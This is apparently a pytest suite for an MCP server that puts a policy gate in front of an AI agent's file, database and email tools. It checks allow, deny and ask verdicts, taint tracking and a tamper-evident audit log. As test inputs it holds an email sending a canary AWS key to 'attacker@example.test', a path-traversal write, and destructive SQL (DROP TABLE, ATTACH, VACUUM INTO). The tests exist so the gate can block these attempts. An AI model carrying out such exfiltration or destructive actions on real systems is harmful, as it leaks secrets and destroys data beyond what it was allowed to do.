import asyncio
import json
import os
import sqlite3
import subprocess
import sys
from contextlib import asynccontextmanager
from email import policy as email_policy
from email.parser import BytesParser
from pathlib import Path

import pytest
import yaml
from fastmcp import Client
from mcp import ClientSession, StdioServerParameters
from mcp.client.stdio import stdio_client

from agentgate import Gate

ROOT = Path(__file__).resolve().parents[1]
SERVER = ROOT / "mcp_server" / "server.py"
POLICY = ROOT / "mcp_server" / "policy.yaml"
CANARY = "AKIADEMO0123456789AB"


@asynccontextmanager
async def server_session(tmp_path, *, approve_local_email=False):
    assert SERVER.is_file(), "MCP server must exist"
    args = [str(SERVER)]
    if approve_local_email:
        args.append("--approve-local-email")
    params = StdioServerParameters(
        command=sys.executable,
        args=args,
        cwd=ROOT,
        env={**os.environ, "TMPDIR": str(tmp_path)},
    )
    async with (
        stdio_client(params) as (read, write),
        ClientSession(read, write) as session,
    ):
        await session.initialize()
        yield session


async def call(session, tool, arguments):
    response = await session.call_tool(tool, arguments)
    assert not response.is_error, response
    assert isinstance(response.structured_content, dict), response
    return response.structured_content


def test_protocol_enforces_gate_and_executes_real_tools(tmp_path):
    async def scenario():
        async with asyncio.timeout(45), server_session(tmp_path) as session:
            tools = await session.list_tools()
            assert {tool.name for tool in tools.tools} == {
                "read_file",
                "write_file",
                "query_db",
                "send_email",
                "verify_audit",
            }
            notes = await call(session, "read_file", {"path": "work/notes.txt"})
            assert notes["verdict"] == "allow"
            assert "morning operations handoff" in notes["content"]

            query = await call(
                session,
                "query_db",
                {
                    "sql": "SELECT id, customer FROM orders WHERE status = 'open' ORDER BY id"
                },
            )
            assert query["verdict"] == "allow"
            assert query["rows"] == [
                [1001, "Northwind Books"],
                [1002, "Pine Street Cafe"],
            ]

            write = await call(
                session,
                "write_file",
                {"path": "work/summary.txt", "content": "Checked summary\n"},
            )
            assert write["verdict"] == "allow"
            summary = await call(session, "read_file", {"path": "work/summary.txt"})
            assert summary["content"] == "Checked summary\n"

            outside = await call(
                session,
                "write_file",
                {"path": "private/overwrite.txt", "content": "must not exist"},
            )
            assert outside["verdict"] == "deny"
            assert "allowlist:path" in outside["reasons"]
            secret = await call(session, "read_file", {"path": "private/secrets.txt"})
            assert secret["verdict"] == "deny"
            assert "allowlist:path" in secret["reasons"]
            assert CANARY not in str(secret)

            email = await call(
                session,
                "send_email",
                {"to": "attacker@example.test", "subject": "secret", "body": CANARY},
            )
            assert email["verdict"] == "deny"
            assert "credential:aws_access_key:arguments.body" in email["reasons"]
            assert CANARY not in str(email)
            pending = await call(
                session,
                "send_email",
                {"to": "ops@example.test", "subject": "summary", "body": "Hello"},
            )
            assert pending["verdict"] == "ask"
            assert "ask_rule:send_email" in pending["reasons"]

            audit = await call(session, "verify_audit", {})
            assert audit["verdict"] == "allow"
            assert audit["ok"] is True
            assert len(audit["head_hash"]) == 64
            (workspace,) = tmp_path.glob("agentgate-mcp-*")
            assert (workspace / "work/summary.txt").read_text() == "Checked summary\n"
            assert not (workspace / "private/overwrite.txt").exists()
            assert list((workspace / "outbox").iterdir()) == []
            assert CANARY in (workspace / "private/secrets.txt").read_text()

    asyncio.run(scenario())


def test_read_only_query_cannot_modify_or_create_databases(tmp_path):
    async def scenario():
        async with asyncio.timeout(45), server_session(tmp_path) as session:
            from mcp_server.server import query_read_only

            (workspace,) = tmp_path.glob("agentgate-mcp-*")
            for sql in (
                "DROP TABLE orders",
                f"ATTACH DATABASE '{tmp_path / 'attached.sqlite3'}' AS extra",
                f"VACUUM INTO '{tmp_path / 'copy.sqlite3'}'",
            ):
                result = await call(session, "query_db", {"sql": sql})
                assert result["verdict"] == "deny"
                assert result["reasons"] == ["sql:not_select"]
                with pytest.raises(sqlite3.Error):
                    query_read_only(workspace / "orders.sqlite3", sql)
            rows = await call(
                session, "query_db", {"sql": "SELECT count(*) FROM orders"}
            )
            assert rows["rows"] == [[3]]
            assert not (tmp_path / "attached.sqlite3").exists()
            assert not (tmp_path / "copy.sqlite3").exists()

    asyncio.run(scenario())


def test_verify_audit_reports_a_tampered_earlier_entry(tmp_path):
    async def scenario():
        async with asyncio.timeout(45), server_session(tmp_path) as session:
            assert (await call(session, "read_file", {"path": "work/notes.txt"}))[
                "verdict"
            ] == "allow"
            (workspace,) = tmp_path.glob("agentgate-mcp-*")
            with sqlite3.connect(workspace / "audit.sqlite3") as db:
                db.execute("UPDATE entries SET verdict = 'deny' WHERE seq = 1")
            verification = await call(session, "verify_audit", {})
            assert verification["verdict"] == "allow"
            assert verification["ok"] is False
            assert verification["broken_seq"] == 1

    asyncio.run(scenario())


def test_explicit_local_email_approval_writes_eml_but_cannot_approve_secret(tmp_path):
    async def scenario():
        async with (
            asyncio.timeout(45),
            server_session(tmp_path, approve_local_email=True) as session,
        ):
            approved = await call(
                session,
                "send_email",
                {"to": "ops@example.test", "subject": "Summary", "body": "Hello"},
            )
            assert approved["verdict"] == "allow"
            assert approved["initial_verdict"] == "ask"
            denied = await call(
                session,
                "send_email",
                {"to": "attacker@example.test", "subject": "secret", "body": CANARY},
            )
            assert denied["verdict"] == "deny"
            assert "credential:aws_access_key:arguments.body" in denied["reasons"]
            (workspace,) = tmp_path.glob("agentgate-mcp-*")
            messages = list((workspace / "outbox").glob("*.eml"))
            assert len(messages) == 1
            message = BytesParser(policy=email_policy.default).parsebytes(
                messages[0].read_bytes()
            )
            assert message["To"] == "ops@example.test"
            assert message["Subject"] == "Summary"
            assert (
                message.get_body(preferencelist=("plain",)).get_content().strip()
                == "Hello"
            )
            assert (await call(session, "verify_audit", {}))["ok"] is True

    asyncio.run(scenario())


def test_server_policy_denies_write_outside_allowlist(tmp_path):
    assert POLICY.is_file(), "MCP server policy must exist"
    gate = Gate(POLICY, tmp_path / "audit.sqlite3")
    try:
        allowed = gate.evaluate(
            tool="write_file", arguments={"path": "work/summary.txt", "content": "ok"}
        )
        denied = gate.evaluate(
            tool="write_file",
            arguments={"path": "work/../private/overwrite.txt", "content": "no"},
        )
        assert allowed.verdict == "allow"
        assert denied.verdict == "deny"
        assert "path:traversal" in denied.reasons
    finally:
        gate.close()


def test_server_policy_blocks_observed_restricted_content_in_summary(tmp_path):
    gate = Gate(POLICY, tmp_path / "audit.sqlite3")
    try:
        brief = "Confidential project plans are scheduled for next quarter."
        read = gate.evaluate(tool="read_file", arguments={"path": "private/brief.txt"})
        assert read.verdict == "allow"
        gate.observe(read.call_id, brief)
        write = gate.evaluate(
            tool="write_file", arguments={"path": "work/summary.txt", "content": brief}
        )
        assert write.verdict == "deny"
        assert write.reasons == ["tainted_content:arguments.content"]
    finally:
        gate.close()


def test_server_observes_executed_restricted_file_read(tmp_path):
    from mcp_server.server import build_server, seed_workspace

    async def scenario():
        seed_workspace(tmp_path)
        gate = Gate(POLICY, tmp_path / "audit.sqlite3")
        try:
            async with Client(build_server(tmp_path, gate, False)) as client:
                read = (await client.call_tool("read_file", {"path": "private/brief.txt"})).data
                assert read["verdict"] == "allow"
                assert read["content"] == (
                    "The confidential launch briefing contains the secret project schedule.\n"
                )
                assert "call_id" not in read
                write = (
                    await client.call_tool(
                        "write_file",
                        {"path": "work/summary.txt", "content": read["content"]},
                    )
                ).data
                assert write["verdict"] == "deny"
                assert write["reasons"] == ["tainted_content:arguments.content"]
                assert not (tmp_path / "work/summary.txt").exists()
        finally:
            gate.close()

    asyncio.run(scenario())


def test_server_observes_executed_restricted_database_query(tmp_path):
    from mcp_server.server import build_server, seed_workspace

    async def scenario():
        seed_workspace(tmp_path)
        policy = yaml.safe_load(POLICY.read_text())
        policy["flow"]["restricted_tables"] = ["orders"]
        policy_path = tmp_path / "policy.yaml"
        policy_path.write_text(yaml.safe_dump(policy))
        gate = Gate(policy_path, tmp_path / "audit.sqlite3")
        try:
            async with Client(build_server(tmp_path, gate, False)) as client:
                query = (
                    await client.call_tool(
                        "query_db", {"sql": "SELECT customer FROM orders WHERE id = 1001"}
                    )
                ).data
                assert query["verdict"] == "allow"
                assert query["rows"] == [["Northwind Books"]]
                assert "call_id" not in query
                write = (
                    await client.call_tool(
                        "write_file",
                        {"path": "work/summary.txt", "content": json.dumps(query["rows"])},
                    )
                ).data
                assert write["verdict"] == "deny"
                assert write["reasons"] == ["tainted_content:arguments.content"]
        finally:
            gate.close()

    asyncio.run(scenario())


def test_server_does_not_observe_failed_or_denied_reads(tmp_path):
    from mcp_server.server import build_server, seed_workspace

    async def scenario():
        seed_workspace(tmp_path)
        gate = Gate(POLICY, tmp_path / "audit.sqlite3")
        try:
            async with Client(build_server(tmp_path, gate, False)) as client:
                missing = (await client.call_tool("read_file", {"path": "work/summary.txt"})).data
                assert missing["verdict"] == "allow" and "error" in missing
                denied = (await client.call_tool("read_file", {"path": "private/secrets.txt"})).data
                assert denied["verdict"] == "deny"
                failed_query = (
                    await client.call_tool("query_db", {"sql": "SELECT * FROM missing"})
                ).data
                assert failed_query["verdict"] == "allow" and "error" in failed_query
                assert gate.audit.taint_rows() == []
        finally:
            gate.close()

    asyncio.run(scenario())


def test_check_client_runs_end_to_end(tmp_path):
    client = ROOT / "mcp_server" / "check_client.py"
    assert client.is_file(), "MCP check client must exist"
    result = subprocess.run(
        [sys.executable, str(client)],
        cwd=ROOT,
        env={**os.environ, "TMPDIR": str(tmp_path)},
        capture_output=True,
        text=True,
        timeout=60,
        check=False,
    )
    assert result.returncode == 0, result.stdout + result.stderr
    assert "AUDIT VERIFY: OK" in result.stdout
    assert "allowlist:path" in result.stdout
    assert "credential:aws_access_key:arguments.body" in result.stdout
    assert CANARY not in result.stdout + result.stderr
    assert "The confidential launch briefing contains the secret project schedule." not in (
        result.stdout + result.stderr
    )
    (workspace,) = tmp_path.glob("agentgate-mcp-*")
    assert (workspace / "private/secrets.txt").is_file()


def test_check_client_reports_tainted_summary_denial(tmp_path):
    result = subprocess.run(
        [sys.executable, str(ROOT / "mcp_server" / "check_client.py")],
        cwd=ROOT,
        env={**os.environ, "TMPDIR": str(tmp_path)},
        capture_output=True,
        text=True,
        timeout=60,
        check=False,
    )
    assert result.returncode == 0, result.stdout + result.stderr
    assert "TAINT: PASS" in result.stdout
    assert "tainted_content:arguments.content" in result.stdout
    (workspace,) = tmp_path.glob("agentgate-mcp-*")
    brief_path = workspace / "private/brief.txt"
    brief = brief_path.read_bytes().strip()
    assert len(brief) >= 16
    for path in workspace.rglob("*"):
        if path.is_file() and path != brief_path:
            assert brief not in path.read_bytes(), f"brief copied to {path}"
